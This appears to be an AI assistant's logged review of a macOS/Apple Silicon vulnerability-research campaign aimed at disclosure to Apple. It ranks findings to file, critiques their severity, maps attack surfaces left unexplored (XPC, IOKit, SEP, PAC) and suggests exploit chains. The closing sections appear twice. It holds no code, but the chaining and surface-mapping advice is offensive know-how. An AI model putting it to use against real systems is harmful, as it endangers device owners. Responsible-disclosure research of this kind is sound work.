A better model for the brief:
- `Critical`: only proven priv-esc, code execution, trust boundary collapse, or persistence.
- `High`: reproducible kernel panic, root-boundary bypass, silent network/security policy manipulation.
- `Medium`: meaningful privacy bypass, local DoS, auth-dependent primitives.
- `Low`: side channels, metadata leaks, partial primitives, speculative chains.

---

**5. Top 3 Priorities For Next Phase**

1. **Convert architecture findings into boundary-bypass proofs**
- Focus on `V-005`, `V-010`, `V-011`, `V-007`, `V-008`.
- Build per-method authz matrices, test methods lacking `_withAuthorization`, fuzz path validation, and validate client identity assumptions.
- This is where the biggest severity upgrades are likely.

2. **Finish the highest-quality reportable set**
- Prepare polished reports for `V-036`, `V-003`, and either `V-042` or `V-012`.
- Keep each report tight: impact, exact repro, affected versions/devices, expected vs actual, and user/security boundary violated.

3. **Do chain-focused research instead of more enumeration**
- Best chains in this brief:
  - `V-015` + `V-009`
  - `V-041` + memory pressure bugs
  - `V-026` + privileged daemon preference consumption
  - privacy aggregation chain: `V-034` + `V-035` + `V-038`
- Chained reports will be stronger than adding more isolated mediums/lows.

**Final assessment:** the campaign is strong reconnaissance and triage work. The next phase should shift from breadth to proof: auth bypasses, exploit chains, and tighter severity discipline. That will materially improve both report acceptance and signal quality.
tokens used
10,006
**1. Overall Methodology Assessment**

The campaign is substantially systematic, but uneven in exploit validation.

**Rating:** `8/10` for breadth, `6/10` for depth, `7/10` overall.

What is strong:
- The work is broad and clearly phased.
- Findings are categorized by verification status, which is good research hygiene.
- Cross-device verification on A18 Pro and M5 materially strengthens the brief.
- You separated “reportable now” from “needs manual verification,” which prevents low-quality filing.

What is weak:
- The severity model is too impact-heavy and not exploit-chain-aware. Several “critical” items are really availability-only.
- Too many findings stop at “architecture confirmed” or “primitive confirmed” without proving the security boundary bypass.
- The brief mixes true vulnerabilities, insecure design, privacy exposure, and “dangerous if a second bug exists” conditions into one list. That inflates apparent density.
- There is limited evidence of negative testing: entitlement boundary mapping, authz matrix testing, per-method client validation fuzzing, persistence testing, and reboot-state behavior.

Blind spots in methodology:
- Not enough end-to-end authorization bypass validation on XPC/root helpers.
- Not enough variant analysis across Intel/macOS versions or sandboxed-app contexts.
- Not enough chaining work: many medium findings become meaningful only in combination.
- Limited hardware/peripheral adversarial testing despite several accessory/firmware/update surfaces being noted.

**Bottom line:** strong enumeration and initial triage; weaker exploit proof, severity calibration, and chain construction.

---

**2. Which Unreported Findings To File Next**

If filing with Apple next, prioritize findings that are:
- fully reproducible,
- security-boundary violations,
- cross-platform or high-user-impact,
- easy for Apple to validate internally.

**File next, in this order:**

1. **V-036 `networksetup` DNS/Proxy Hijack**
- Best next report.
- It is end-to-end validated, trivial, silent, persistent, and clearly crosses a privileged configuration boundary.
- This is stronger than many crash-only findings because it enables interception, traffic redirection, and enterprise impact.

2. **V-003 IOAESAccelerator Uninterruptible Kernel Hang**
- Clean, reproducible, cross-device, kernel-impacting, and likely easy for Apple to root-cause.
- Availability-only, but solidly reportable.

3. **V-042 `security.mac.sandbox.audio_active` writable sysctl**
- If the flag really influences microphone access/indicator decisions, this is high-value.
- Before filing, verify the actual behavioral effect, not just writability. If it suppresses indicator/UI or changes access control, it becomes much stronger.

4. **V-038 Combined Device Fingerprint**
- Strong privacy report if the PoC is concise and you can show persistence across privacy resets.
- Apple may treat the individual data points as expected, but the aggregate bypass argument is credible if demonstrated well.

5. **V-012 Bonjour MAC Address Leak**
- Good privacy filing, especially if you show it defeats Private WiFi Address goals in practice.
- Better if tied to concrete user tracking across network changes.

6. **V-041 `vm.panic_ws_crash` kernel panic enabler**
- File only after verifying writability to `1` and demonstrating the two-step panic safely.
- As written, it is not ready; presence alone is not enough.

**Do not file yet without more validation:**
- **V-004** BT firmware upload: interesting, but currently too speculative.
- **V-005** writeconfig: potentially severe, but the actual bypass is not shown.
- **V-007/V-008/V-009/V-010/V-011**: mostly “dangerous architecture” until a boundary bypass or exploitable path is demonstrated.

---

**3. Missed Attack Surfaces**

The campaign covered many local surfaces, but several important Apple Silicon surfaces appear underexplored or absent:

- **SEP / LocalAuthentication / keybag message interfaces**
  - You touched AppleKeyStore and Touch ID leakage, but not enough SEP-facing malformed request analysis.

- **PAC / BTI / ptrauth-related attack paths**
  - For Apple Silicon research, exploitability analysis should include ptrauth bypass opportunities and crash triage for PAC failures.

- **DriverKit / dext ecosystem beyond Bluetooth**
  - USB, HID, Thunderbolt, storage, camera, and vendor dexts deserve the same scrutiny as the MT7932 path.

- **IOKit external method authorization matrixing**
  - A systematic selector-by-selector entitlement and open-type map across exposed UserClients would likely produce more concrete bugs than broad daemon surveying.

- **XPC deserialization surfaces**
  - Especially `NSSecureCoding`, `NSXPCEncoder`, file URL handling, bookmark resolution, and symlink/path canonicalization across root daemons.

- **Launchd / XPC service bootstrap and Mach service registration abuse**
  - Mach lookup rights, privileged helper registration, and bootstrap namespace confusion are not obvious in the brief.

- **TCC broker and privacy daemon internals**
  - You found preference injection and metadata leaks, but not much direct TCC decision-path testing.

- **Virtualization / Rosetta / hypervisor interfaces**
  - These are relevant on Apple Silicon and often expose privileged parsing/configuration surfaces.

- **Accessory/proximity stacks**
  - AirDrop, Continuity, NearbyInteraction, UWB, Baseband handoff paths, AirPlay pairing state machines, external accessory protocols.

- **Filesystem and snapshot surfaces**
  - APFS ioctl paths, firmlinks, sealed system volume edge cases, snapshot metadata, archive/parsing helpers.

- **GPU / AGX user clients**
  - You noted telemetry side channels, but not the richer kernel/GPU attack surface.

- **Power management / sleep-wake / hibernation state transitions**
  - Apple Silicon often has security-relevant bugs around suspend/resume, lock-state transitions, and background agents.

---

**4. CVSS / Severity Critique**

The brief’s labels are often not aligned with CVSS-style severity.

**Overrated:**
- **V-001, V-002, V-003:** kernel panic/hang should generally be `HIGH`, not `CRITICAL`, unless you prove code execution, persistence, or broad system compromise.
- **V-014, V-015:** resource exhaustion / daemon kill paths are usually `MEDIUM` to `HIGH`, depending on reliability and impact, not automatically high.
- **V-013:** file existence oracle is not `HIGH`; it is `LOW` or `MEDIUM` depending on precision and scope.
- **V-007, V-008, V-009, V-010:** “root daemon with weak sandbox” is not itself high severity without a client bug or auth bypass.
- **V-038:** 1168-bit aggregate fingerprint is impactful, but Apple may view this as privacy hardening unless the report shows a concrete policy bypass. High is arguable; medium is more realistic in triage terms.

**Underrated:**
- **V-036:** should be treated as at least `HIGH`. It enables silent traffic redirection and enterprise-impacting tampering, not just configuration abuse.
- **V-033:** clipboard monitoring is stronger than low-level privacy leakage; `MEDIUM` is more appropriate.
- **V-035:** full-text Spotlight query access is likely `MEDIUM`, potentially `HIGH` in enterprise/user-data contexts.
- **V-034:** keychain metadata enumeration is likely `MEDIUM`, not low, if it exposes account identities and location history.

**Needs proof before severity can be justified:**
- **V-004:** potentially critical, currently unproven.
- **V-005:** potentially high/critical, currently architectural.
- **V-041/V-042/V-043/V-044:** writable sysctl exposure severity depends on demonstrated effect, not just mutability.

A better model for the brief:
- `Critical`: only proven priv-esc, code execution, trust boundary collapse, or persistence.
- `High`: reproducible kernel panic, root-boundary bypass, silent network/security policy manipulation.
- `Medium`: meaningful privacy bypass, local DoS, auth-dependent primitives.
- `Low`: side channels, metadata leaks, partial primitives, speculative chains.

---

**5. Top 3 Priorities For Next Phase**

1. **Convert architecture findings into boundary-bypass proofs**
- Focus on `V-005`, `V-010`, `V-011`, `V-007`, `V-008`.
- Build per-method authz matrices, test methods lacking `_withAuthorization`, fuzz path validation, and validate client identity assumptions.
- This is where the biggest severity upgrades are likely.

2. **Finish the highest-quality reportable set**
- Prepare polished reports for `V-036`, `V-003`, and either `V-042` or `V-012`.
- Keep each report tight: impact, exact repro, affected versions/devices, expected vs actual, and user/security boundary violated.

3. **Do chain-focused research instead of more enumeration**
- Best chains in this brief:
  - `V-015` + `V-009`
  - `V-041` + memory pressure bugs
  - `V-026` + privileged daemon preference consumption
  - privacy aggregation chain: `V-034` + `V-035` + `V-038`
- Chained reports will be stronger than adding more isolated mediums/lows.

**Final assessment:** the campaign is strong reconnaissance and triage work. The next phase should shift from breadth to proof: auth bypasses, exploit chains, and tighter severity discipline. That will materially improve both report acceptance and signal quality.
